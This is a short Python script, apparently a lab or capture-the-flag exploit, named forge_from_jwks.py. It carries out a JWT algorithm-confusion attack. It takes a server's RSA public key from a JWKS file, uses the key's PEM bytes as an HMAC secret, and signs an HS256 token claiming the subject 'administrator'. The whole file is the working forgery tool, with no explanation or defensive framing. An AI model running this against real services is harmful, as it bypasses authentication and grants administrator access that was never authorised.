import base64
import hashlib
import hmac
import json
import sys
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa


def b64(value):
    return base64.urlsafe_b64encode(value).rstrip(b"=").decode()


def ub64(value):
    return base64.urlsafe_b64decode(value + "=" * (-len(value) % 4))


if len(sys.argv) != 3:
    raise SystemExit("usage: forge_from_jwks.py jwks.json output.jwt")
jwk = json.load(open(sys.argv[1], encoding="utf-8"))["keys"][0]
n = int.from_bytes(ub64(jwk["n"]), "big")
e = int.from_bytes(ub64(jwk["e"]), "big")
key = rsa.RSAPublicNumbers(e, n).public_key().public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)
header = b64(b'{"typ":"JWT","alg":"HS256"}')
payload = b64(b'{"sub":"administrator"}')
signing_input = f"{header}.{payload}".encode()
signature = hmac.new(key, signing_input, hashlib.sha256).digest()
open(sys.argv[2], "w", encoding="utf-8").write(f"{header}.{payload}.{b64(signature)}\n")
print(sys.argv[2])
